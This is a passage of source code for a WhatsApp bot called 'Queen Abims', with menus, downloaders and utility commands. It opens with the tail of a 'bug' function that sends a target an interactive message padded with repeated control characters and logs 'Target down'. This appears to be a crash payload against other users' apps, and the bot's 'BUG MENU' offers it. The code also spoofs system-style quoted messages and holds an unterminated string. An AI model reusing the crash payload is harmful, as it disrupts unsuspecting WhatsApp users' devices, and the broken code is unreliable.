buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}, {
name: "single_select",
buttonParamsJson: `{"title":"${"\u0018".repeat(amount)}","sections":[{"title":"Flow Button","rows":[]}]}`
}
]
}
}
},
carouselMessage: {
cards: []
}
}
}), {
userJid: isTarget,
quoted: null
});

await shammy.relayMessage(isTarget, pesan.message, jids ? {
participant: { jid: isTarget }
} : {});
console.log("Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 Target down 😈")
}

///bug func end

switch(command) {
case 'Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑menu': {
if (isban) return reply(' YOUR BANNED FROM DOING THIS ASSHOLE');
if (!isCreator) return m.reply("```for Owner only```.");
let Menu = `𝗜𝗻𝗳𝗼
 ▢ Developer : 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †
 ▢ Prefix : Multi

𝗢𝘄𝗻𝗲𝗿
 ▢ Addowner
 ▢ Delown
 ▢ Addprem
 ▢ Delprem
 ▢ Public
 ▢ Self
 `
shammy.sendMessage(m.chat, {
  image: { url: global.gambar },
  caption: Menu,
  footer: "Simple WhatsApp Bot By 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †",
  headerType: 4,
  hasMediaAttachment: true,
  contextInfo: {
    mentionedJid: [m.chat],
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast",
    forwardingScore: 99999,
    isForwarded: true,
    forwardedNewsletterMessageInfo: {
      newsletterJid: "120363269950668068@newsletter",
      serverMessageId: 1,
      newsletterName: "𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 Tech"
    }
  }
}, { quoted: m });
}
break;
case "menu": {
await shammy.sendMessage(from, { react: { text: "🥵", key: m.key } });
    await loading();

    const menuImages = [
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal47.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal87.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal73.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal68.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal95.png'
    ];
    const shammyImageUrl = menuImages[Math.floor(Math.random() * menuImages.length)];

    const menuText = `
▄︻デ══━一  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑  一━══デ︻▄

╔═══════════════════╗
   👤 𝗨𝗦𝗘𝗥 : ${m.pushName}
   🤖 𝗕𝗢𝗧  : Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑
   🛠 𝗗𝗘𝗩  : 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †
   🔐 𝗠𝗢𝗗𝗘 : ${shammy.public ? 'Public' : 'Self'}
   ⏱ 𝗣𝗜𝗡𝗚 : ${latensi.toFixed(4)} sec
   ⌬ 𝗣𝗥𝗘𝗙𝗜𝗫 : ${prefix}
╚═══════════════════╝

┌─✦ 𝗠𝗔𝗦𝗧𝗘𝗥 𝗠𝗘𝗡𝗨
│
│ • .𝗢𝗪𝗡𝗘𝗥𝗠𝗘𝗡𝗨
│ • .𝗚𝗥𝗢𝗨𝗣𝗠𝗘𝗡𝗨
│ • .𝗙𝗨𝗡𝗠𝗘𝗡𝗨
│ • .𝗗𝗢𝗪𝗡𝗟𝗢𝗔𝗗𝗠𝗘𝗡𝗨
│ • .𝗕𝗢𝗧𝗠𝗘𝗡𝗨
│
└─────────────────

🔗 𝗣𝗔𝗜𝗥𝗜𝗡𝗚 𝗟𝗜𝗡𝗞 :
t.me/QueenAbimsBot


⚡ 𝗣𝗢𝗪𝗘𝗥𝗘𝗗 𝗕𝗬 Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑` ;

    const fakeSystem = {
        key: {
            remoteJid: "status@broadcast",
            fromMe: false,
            id: "FakeID12345",
            participant: "0@s.whatsapp.net"
        },
        message: { conversation: "Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 " }
    };

    const uploadedImage = await prepareWAMessageMedia(
        { image: { url: shammyImageUrl } },
        { upload: shammy.waUploadToServer }
    );

    const msg = generateWAMessageFromContent(m.chat, {
        viewOnceMessage: {
            message: {
                interactiveMessage: proto.Message.InteractiveMessage.create({
                    body: proto.Message.InteractiveMessage.Body.create({
                        text: menuText
                    }),
                    footer: proto.Message.InteractiveMessage.Footer.create({
                        text: "𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †"
                    }),
                    header: proto.Message.InteractiveMessage.Header.create({
                        title: "Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑",
                        subtitle: "🇦🇱 Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 WhatsApp Bot",
                        hasMediaAttachment: false,
                        imageMessage: uploadedImage.imageMessage
                    }),
                    nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                        buttons: [
                            {
                                name: "cta_url",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "🅿︎🅰︎🅸︎🆁︎",
                                    url: "https://t.me/QueenAbimsBot"
                                })
                            },
                            {
                                name: "quick_reply",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "🅰︎🅻︎🅻︎🅼︎🅴︎🅽︎🆄︎",
                                    id: ".allmenu"
                                })
                            }
                        ]
                    })
                })
            }
        }
    }, { userJid: m.chat, quoted: fakeSystem });

    await shammy.relayMessage(m.chat, msg.message, { messageId: msg.key.id });
}
break;
case 'mainmenu': {
const shammyImageUrl = 'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal68.png'; // replace with your actual image URL
const menuText = `
BOT MENU 
✦ ʜᴇʟʟᴏ ${m.pushName}
✦ ʙᴏᴛ ɴᴀᴍᴇ 「${botname}」
✦ sᴛᴀᴛᴜs : active 
✦ ʀᴜɴᴛɪᴍᴇ ${runtime(process.uptime())}
✦ ᴏᴡɴᴇʀ ${ownername}
✦ ᴠᴇʀsɪᴏɴ 1
[̲̅✞̲̅]̲̅→━━━━━━━━━━━━
✞̲̅━━━━━━━━━━━━━━━━━━━ ✞̲̅
      🇦🇱  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑      
✞̲̅━━━━━━━━━━━━━━━━━━━ ✞̲̅

🇦🇱 𝗠𝗔𝗜𝗡 𝗠𝗘𝗡𝗨

🍿 ──❥  𝐌𝐄𝐍𝐔𝐀𝐋𝐋
🧝‍♀️ ──❥  𝐅𝐔𝐍𝐌𝐄𝐍𝐔
✨ ──❥  𝐒𝐓𝐈𝐂𝐊𝐄𝐑𝐌𝐄𝐍𝐔
💛 ──❥  𝐀𝐍𝐈𝐌𝐄𝐌𝐄𝐍𝐔
📸 ──❥  𝐄𝐏𝐇𝐎𝐓𝐎𝐌𝐄𝐍𝐔
👑 ──❥  𝐎𝐖𝐍𝐄𝐑𝐌𝐄𝐍𝐔
🥤 ──❥  𝐎𝐓𝐇𝐄𝐑𝐌𝐄𝐍𝐔
💻 ──❥  𝐃𝐎𝐖𝐍𝐋𝐎𝐀𝐃𝐌𝐄𝐍𝐔
📒 ──❥  𝐆𝐑𝐎𝐔𝐏𝐌𝐄𝐍𝐔
⚠️ ──❥  𝐁𝐔𝐆𝐌𝐄𝐍𝐔


✦ ━━━━━━━━━━━━━━━━━━━ ✦ `;
const fakeSystem = {
  key: {
    remoteJid: "status@broadcast",
    fromMe: false,
    id: "FakeID12345",
    participant: "0@s.whatsapp.net"
  },
  message: {
    conversation: " Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 PROJECT 🍁"
  }
};
// process tmr
await shammy.sendMessage(from, {
  image: { url: shammyImageUrl },
  caption: menuText
}, { quoted: fakeSystem });
await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;

case 'menu2': {
await shammy.sendMessage(from, { react: { text: "🥶", key: m.key } });
    const menuImages = [
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal87.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal47.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal35.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal95.png',
        'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal68.png'
    ];

    // Random image
    const shammyImageUrl = menuImages[Math.floor(Math.random() * menuImages.length)];

    const menuText = `
╔═══════════════════════╗
║       🇦🇱 Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 🇦🇱      
╟───────────────────────╢
║ ✦ Hello ${m.pushName}
║ ✦ Bot     : ${botname}
║ ✦ Status  : Active
║ ✦ Uptime  : ${runtime(process.uptime())}
║ ✦ Owner   : ${ownername}
║ ✦ Version : 1.0
╚═══════════════════════╝
➣𖤛❖ Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 ❖𖤛➣
━━━━━━━━━━━━━━━
Choose a menu below 👇
`;

    await shammy.sendMessage(from, {
        image: { url: shammyImageUrl },
        caption: menuText,
        footer: "☠ 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 † ☠",
        buttons: [
            { buttonId: "allmenu", buttonText: { displayText: "🤐 ALL MENU" }, type: 1 },
            { buttonId: "funmenu", buttonText: { displayText: "🤨 FUN MENU" }, type: 1 },
            { buttonId: "stickermenu", buttonText: { displayText: "😬 STICKER MENU" }, type: 1 },
            { buttonId: "animemenu", buttonText: { displayText: "🤠 ANIME MENU" }, type: 1 },
            { buttonId: "ephotomenu", buttonText: { displayText: "😶‍🌫️ EPHOTO MENU" }, type: 1 },
            { buttonId: "ownermenu", buttonText: { displayText: "🤠 OWNER MENU" }, type: 1 },
            { buttonId: "othermenu", buttonText: { displayText: "🥶 OTHER MENU" }, type: 1 },
            { buttonId: "downloadmenu", buttonText: { displayText: "💻 DOWNLOAD MENU" }, type: 1 },
            { buttonId: "groupmenu", buttonText: { displayText: "🤯 GROUP MENU" }, type: 1 },
            { buttonId: "bugmenu", buttonText: { displayText: "💢 BUG MENU" }, type: 1 }
        ],
        headerType: 4
    }, { quoted: m });

    await sleep(2000);

    await shammy.sendMessage(m.chat, {
        audio: shammyieplay,
        mimetype: 'audio/mpeg'
    }, { quoted: m });

    followNewsletter(channelId, shammy);
}
break;

case 'buttonmenu': {
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');

    const caption = `
╔═══════════════════════╗
║   🇦🇱 Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 🇦🇱
╟───────────────────────╢
║ ✦ Hello ${m.pushName}
║ ✦ Bot     : ${botname}
║ ✦ Status  : Active
║ ✦ Uptime  : ${runtime(process.uptime())}
║ ✦ Owner   : ${ownername}
║ ✦ Version : v1.5
╚═══════════════════════╝
✦ ━━━━━━━━━━━━━━━━━━━ ✦
        Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑     
✦ ━━━━━━━━━━━━━━━━━━━ ✦

🇦🇱 𝗠𝗔𝗜𝗡 𝗠𝗘𝗡𝗨

🍿 ──❥  𝐌𝐄𝐍𝐔𝐀𝐋𝐋
🧝‍♀️ ──❥  𝐅𝐔𝐍𝐌𝐄𝐍𝐔
✨ ──❥  𝐒𝐓𝐈𝐂𝐊𝐄𝐑𝐌𝐄𝐍𝐔
💛 ──❥  𝐀𝐍𝐈𝐌𝐄𝐌𝐄𝐍𝐔
📸 ──❥  𝐄𝐏𝐇𝐎𝐓𝐎𝐌𝐄𝐍𝐔
👑 ──❥  𝐎𝐖𝐍𝐄𝐑𝐌𝐄𝐍𝐔
🥤 ──❥  𝐎𝐓𝐇𝐄𝐑𝐌𝐄𝐍𝐔
💻 ──❥  𝐃𝐎𝐖𝐍𝐋𝐎𝐀𝐃𝐌𝐄𝐍𝐔
📒 ──❥  𝐆𝐑𝐎𝐔𝐏𝐌𝐄𝐍𝐔
⚠️ ──❥  𝐁𝐔𝐆𝐌𝐄𝐍𝐔

✦ ━━━━━━━━━━━━━━━━━━━ ✦`;

    await shammy.sendMessage(m.chat, {
        image: { url: "https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal35.png" },
        caption,
        mentions: [m.sender],
        footer: "☠ 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 † ☠",
        buttons: [
            { buttonId: "menuall", buttonText: { displayText: "🍿 ALL MENU" }, type: 1 },
            { buttonId: "funmenu", buttonText: { displayText: "🧝 FUN MENU" }, type: 1 },
            { buttonId: "groupmenu", buttonText: { displayText: "📒 GROUP MENU" }, type: 1 }
        ],
        headerType: 6,
        viewOnce: true,
        quoted: m,
        contextInfo: {
            isForwarded: true,
            forwardingScore: 99999,
            forwardedNewsletterMessageInfo: {
                newsletterJid: `120363269950668068@newsletter`,
                newsletterName: `Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑`
            }
        }
    });
}
break;

case 'antilink': {
    if (!m.isGroup) return reply("This command only works in group chats.");
    if (!isAdmins) return reply("Only group admins can use this command.");
    if (!args[0]) return reply("Use: .antilink on / off");

    const status = args[0].toLowerCase();

    if (status === 'on') {
        global._antilink[m.chat] = true;
        return reply("Antilink is now *enabled* in this group.");
    } else if (status === 'off') {
        global._antilink[m.chat] = false;
        return reply("Antilink is now *disabled* in this group.");
    } else {
        return reply("Invalid argument. Use on/off.");
    }
}
break;
case "genpass": {
    if (isban) return;
    const length = parseInt(m.text.split(' ')[1]) || 12;
    const charset = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*";
    let password = "";
    for (let i = 0; i < length; i++) {
        password += charset.charAt(Math.floor(Math.random() * charset.length));
    }
    await shammy.sendMessage(m.chat, { text: `🔐 Generated Password:\n\`${password}\`\n\n*Do not share with anyone!*` }, { quoted: m });
}
break;
case "morse": {
    try {
        // Check if user is banned
        if (isban) return reply('BUY PREMIUM BRO, Or beg to be Unban');
        
        // Check if message text exists
        if (!m.text || m.text.length < 7) {
            await shammy.sendMessage(m.chat, { 
                text: "❌ Please provide text to convert to Morse code.\n\nExample: .morse hello world" 
            }, { quoted: m });
            return;
        }
        
        const morseCode = {
            'A': '.-', 'B': '-...', 'C': '-.-.', 'D': '-..', 'E': '.', 'F': '..-.', 'G': '--.', 'H': '....', 
            'I': '..', 'J': '.---', 'K': '-.-', 'L': '.-..', 'M': '--', 'N': '-.', 'O': '---', 'P': '.--.', 
            'Q': '--.-', 'R': '.-.', 'S': '...', 'T': '-', 'U': '..-', 'V': '...-', 'W': '.--', 'X': '-..-', 
            'Y': '-.--', 'Z': '--..', ' ': '/', '1': '.----', '2': '..---', '3': '...--', '4': '....-', 
            '5': '.....', '6': '-....', '7': '--...', '8': '---..', '9': '----.', '0': '-----',
            '.': '.-.-.-', ',': '--..--', '?': '..--..', "'": '.----.', '!': '-.-.--', '/': '-..-.', 
            '(': '-.--.', ')': '-.--.-', '&': '.-...', ':': '---...', ';': '-.-.-.', '=': '-...-', 
            '+': '.-.-.', '-': '-....-', '_': '..--.-', '"': '.-..-.', '$': '...-..-', '@': '.--.-.'
        };
        
        // Extract text after command (more reliable method)
        const commandPrefix = m.text.split(' ')[0]; // Get the command used (.morse)
        const text = m.text.slice(commandPrefix.length).trim().toUpperCase();
        
        if (!text) {
            await shammy.sendMessage(m.chat, { 
                text: "❌ Please provide text to convert to Morse code.\n\nUsage: .morse your text here\nExample: .morse SOS" 
            }, { quoted: m });
            return;
        }
        
        let morse = '';
        let unknownChars = [];
        
        // Convert each character to Morse code
        for (let char of text) {
            if (morseCode[char]) {
                morse += morseCode[char] + ' ';
            } else {
                morse += `[${char}] `; // Mark unknown characters
                unknownChars.push(char);
            }
        }
        
        const morseResult = morse.trim();
        let response = `📡 *Morse Code Converter*\n\n`;
        response += `📝 *Original Text:* ${text}\n`;
        response += `🔣 *Morse Code:* \`${morseResult}\`\n`;
        
        if (unknownChars.length > 0) {
            response += `\n⚠️ *Unknown Characters:* ${unknownChars.join(', ')}`;
        }
        
        response += `\n\n💡 *Tip:* Use \`.morse decode\` to convert Morse code back to text.`;
        
        await shammy.sendMessage(m.chat, { text: response }, { quoted: m });
        
    } catch (error) {
        console.error('Error in morse command:', error);
        await shammy.sendMessage(m.chat, { 
            text: "❌ An error occurred while converting to Morse code. Please try again." 
        }, { quoted: m });
    }
}
break;
case 'audiomack': {
    if (!text) return reply(`*Example*: ${prefix + command} <link>`);

    try {
        const axios = require("axios");

        // Fetch song data
        const apiUrl = `https://api.paxsenix.biz.id/dl/audiomack?url=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl);

        if (!response.data.ok) {
            reply(`❌ *Failed to fetch the song! Please check the link and try again.*`);
            return;
        }

        // Extract song details
        const { url, title, creator, directUrl } = response.data;

        // Send audio file
        await shammy.sendMessage(m.chat, {
            audio: { url: directUrl },
            mimetype: 'audio/mp4',
            fileName: `${title}.mp3`,
            caption: `🎵 *Here's your song:*`
        }, { quoted: m });

        // Send as a document
        await shammy.sendMessage(m.chat, {
            document: { url: directUrl },
            mimetype: 'audio/mp3',
            fileName: `${title}.mp3`,
            caption: `> Generated`
        }, { quoted: m });

    } catch (error) {
        console.error('Error during Audiomack command:', error);
        reply(`❌ *An error occurred while processing your request. Please try again later.*`);
    }
    break;
}

case 'age': case 'birthdate': {
  if (isban) return reply('BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!text) return reply("Example: .age 1990-12-25");
  
  try {
    let birthDate = new Date(text);
    let today = new Date();
    
    let years = today.getFullYear() - birthDate.getFullYear();
    let months = today.getMonth() - birthDate.getMonth();
    let days = today.getDate() - birthDate.getDate();
    
    if (days < 0) {
      months--;
      days += new Date(today.getFullYear(), today.getMonth(), 0).getDate();
    }
    if (months < 0) {
      years--;
      months += 12;
    }
    
    reply(`🎂 Age Calculator
• Birth Date: ${birthDate.toDateString()}
• Age: ${years} years, ${months} months, ${days} days
• Total Days: ${Math.floor((today - birthDate) / (1000 * 60 * 60 * 24))} days`);
  } catch (err) {
    reply('Error calculating age: ' + err.message);
  }
}
break;
 case 'menuall': {
 await shammy.sendMessage(from, { react: { text: "😱", key: m.key } });
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${menuall(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;  

case 'groupmenu': {
await shammy.sendMessage(from, { react: { text: "😈", key: m.key } });
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${groupmenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;
case 'song': {
    if (!text) return reply(`*Example:* ${prefix + command} Morayo by Wizkid`);

    try {
        const query = text.trim();
        reply('🔍 Searching for your song request...');

        // Step 1: Search YouTube using yts for video data
        const search = await yts(query);
        const video = search.videos[0];

        if (!video) {
            return reply(`❌ No results found for: *${query}*`);
        }

        const videoUrl = video.url;
        const videoTitle = video.title;
        const videoThumbnail = video.thumbnail;
        const videoDuration = video.duration.timestamp;
        const author = video.author.name;

        // Step 2: Send preview
        const infoMessage = `*Void Xd- Music Player*\n` +
                            `🎵 *Title:* ${videoTitle}\n` +
                            `🎤 *Artist:* ${author}\n` +
                            `⏱️ *Duration:* ${videoDuration}\n` +
                            `🔗 *Source:* YouTube`;

        await shammy.sendMessage(m.chat, {
            caption: infoMessage,
            image: { url: videoThumbnail }
        }, { quoted: m });

        // Step 3: Fetch audio download link using PrexzyVilla play API
        const audioApiUrl = `https://apis.prexzyvilla.site/download/play?q=${encodeURIComponent(query)}`;
        const audioRes = await axios.get(audioApiUrl);

        if (audioRes.data.status && audioRes.data.data) {
            const { download_url } = audioRes.data.data.download;
            const { title } = audioRes.data.data.metadata;

            // Step 4: Send the audio as a voice note
            await shammy.sendMessage(m.chat, {
                audio: { url: download_url },
                mimetype: 'audio/mp4',
                ptt: true, // Send as voice note
                fileName: `${title.replace(/[^\w\s]/gi, '')}.mp3`,
                caption: `🎧 *Here's your song:*\n${title} - ${author}`
            }, { quoted: m });
        } else {
            reply("❌ Failed to fetch the audio. Please try again.");
        }

        // Step 5: Fetch video download link using PrexzyVilla ytmp4 API
        const videoApiUrl = `https://apis.prexzyvilla.site/download/ytmp4?url=${encodeURIComponent(videoUrl)}`;
        const videoRes = await axios.get(videoApiUrl);

        if (videoRes.data.status && videoRes.data.data) {
            const { downloadURL, title } = videoRes.data.data;

            // Step 6: Send the video
            await shammy.sendMessage(m.chat, {
                video: { url: downloadURL },
                mimetype: 'video/mp4',
                fileName: `${title.replace(/[^\w\s]/gi, '')}.mp4`,
                caption: `🎬 *Here is your video:*\n${title} - ${author}`
            }, { quoted: m });
        } else {
            reply("❌ Failed to fetch the video. Please try again.");
        }

    } catch (err) {
        console.error("Error in song command:", err);
        reply(`*An error occurred while processing your request. Please try again later.*`);
    }
    break;
}               
case 'bugmenu': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${bugmenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
case 'allmenu': {
await shammy.sendMessage(from, { react: { text: "💦", key: m.key } });
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${allmenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;          
case 'downloadmenu': {
await shammy.sendMessage(from, { react: { text: "😏", key: m.key } });
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${downloadmenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;  
case 'othermenu': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${othermenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;  
case 'ownermenu': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${ownermenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;  
case 'funmenu': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${funmenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;
case 'stickermenu': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${stickermenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;
case 'ephotomenu': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${ephotomenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;
case 'autotyping': {
  if (!args[0]) return reply('🛠️ ᴜsᴀɢᴇ:\n\nautotyping on/off\n> Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 ');
  if (args[0] === 'on') {
    global.autoTyping = true;
    reply('✅ 𝗔𝗨𝗧𝗢 𝗧𝗬𝗣𝗜𝗡𝗚 𝗘𝗡𝗔𝗕𝗟𝗘𝗗.');
  } else if (args[0] === 'off') {
    global.autoTyping = false;
    reply('❌ 𝗔𝗨𝗧𝗢 𝗧𝗬𝗣𝗜𝗡𝗚 𝗗𝗜𝗦𝗔𝗕𝗟𝗘𝗗.');
  }
}
break;
case 'autorecord': {
  if (!args[0]) return reply('🥺 ᴜsᴀɢᴇ:\n\nautorecord on/off');
  if (args[0] === 'on') {
    global.autoRecording = true;
    reply('✅ 𝗔𝗨𝗧𝗢 𝗥𝗘𝗖𝗢𝗥𝗗𝗜𝗡𝗚 𝗘𝗡𝗔𝗕𝗟𝗘𝗗.');
  } else if (args[0] === 'off') {
    global.autoRecording = false;
    reply('❌ 𝗔𝗨𝗧𝗢 𝗥𝗘𝗖𝗢𝗥𝗗𝗜𝗡𝗚 𝗗𝗜𝗦𝗔𝗕𝗟𝗘𝗗.');
  }
}
break;
case 'animemenu': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  let tek = `${animemenu(prefix, hituet)}`
await shammy.sendMessage(m.chat, {
text: tek,
contextInfo: {
externalAdReply: {  
title: botname,
body: `${botname}`,
thumbnailUrl: global.thumbnail,
sourceUrl: wagc,
mediaType: 1,
renderLargerThumbnail: true
}}}, { quoted: m})
       await sleep(2000)

await shammy.sendMessage(m.chat, {

audio: shammyieplay,

mimetype: 'audio/mpeg'

}, { quoted: m

})


}
break;
case "menutype": case "typemenu": { 
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    await shammy.sendMessage(m.chat, { 
        footer: `© ${botname}`, 
        buttons: [ 
            { 
                buttonId: 'action', 
                buttonText: { displayText: 'SELECT YOUR DESIRED MENU TYPE' }, 
                type: 4, 
                nativeFlowInfo: { 
                    name: 'single_select', 
                    paramsJson: JSON.stringify({ 
                        title: ' Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑, 
                        sections: [ 
                            { 
                                title: 'Available menu Options', 
                                rows: [ 
                                    { title: 'MENU 1🌹', id: '.menu' }, 
                                    { title: 'MENU 2🌹', id: '.menu2' }, 
                                    { title: 'MENU 3🌹', id: '.menu3' } 
                                ] 
                            } 
                        ] 
                    }) 
                } 
            } 
        ], 
        headerType: 1, 
        viewOnce: true, 
        image: { url: global.thumbnail }, 
        caption: "\n*CHOOSE*" 
    }, { quoted: m }); 

